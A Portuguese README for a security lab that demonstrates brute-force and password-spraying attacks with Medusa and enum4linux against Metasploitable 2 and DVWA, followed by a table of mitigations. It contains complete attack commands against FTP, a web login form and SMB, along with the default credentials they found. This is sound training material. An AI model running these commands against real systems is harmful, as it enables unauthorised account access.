# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para demonstrar cenários de ataques de força bruta e *password spraying* em ambiente controlado, utilizando **Kali Linux**, **Metasploitable 2** e **DVWA**, além de apresentar medidas de mitigação.

## Ambiente de Laboratório
- **Atacante:** Kali Linux (VirtualBox - Rede Host-Only)
- **Alvo:** Metasploitable 2 / DVWA (VirtualBox - Rede Host-Only)
- **Ferramentas:** `medusa`, `nmap`, `enum4linux`

---

## Estrutura do Repositório
- `/wordlists`: Listas simples de usuários e senhas utilizadas nos testes.
- `/evidencias`: Logs gerados automaticamente pela execução dos comandos.
- `/images`: Capturas de tela dos testes e validações *(opcional)*.
- `auto_lab.sh`: Script em Bash para automatizar o reconhecimento e os ataques.

---

## Cenários Executados

### 1. Força Bruta em FTP (Porta 21)
Simulação de ataque de dicionário contra o serviço vsftpd.
```bash
medusa -h 192.168.65.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```
- **Validação:** Acesso validado via `ftp 192.168.65.101` com as credenciais descobertas (`msfadmin:msfadmin`).

### 2. Força Bruta em Formulário Web - DVWA (Porta 80)
Automação de tentativas de login no painel web do DVWA (nível *Low*).
```bash
medusa -h 192.168.65.101 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```
- **Validação:** Login bem-sucedido no navegador com as credenciais encontradas (`admin:password`).

### 3. Enumeração e Password Spraying em SMB (Portas 139/445)
Enumeração de usuários válidos seguida de *password spraying* (testar uma senha comum contra vários usuários para evitar bloqueio de conta).
```bash
enum4linux -U 192.168.65.101
medusa -h 192.168.65.101 -U wordlists/users.txt -p msfadmin -M smbnt -t 4
```
- **Validação:** Listagem de compartilhamentos com `smbclient -L //192.168.65.101 -U msfadmin`.

---

## Recomendações de Mitigação

| Serviço | Vulnerabilidade | Mitigação Recomendada |
| :--- | :--- | :--- |
| **FTP** | Credenciais fracas e tráfego em texto claro | Substituir por **SFTP/SCP**, aplicar políticas de senha forte e usar **Fail2Ban** para bloquear IPs após falhas repetidas. |
| **Web (DVWA)** | Ausência de limite de tentativas | Implementar **Rate Limiting**, bloqueio temporário de conta, **CAPTCHA** após falhas e **MFA** (Autenticação Multifator). |
| **SMB** | Enumeração anônima e senhas padrão | Desabilitar SMBv1, restringir acesso anônimo (`restrict anonymous`), aplicar **Account Lockout Policy** e segmentar a rede via firewall. |
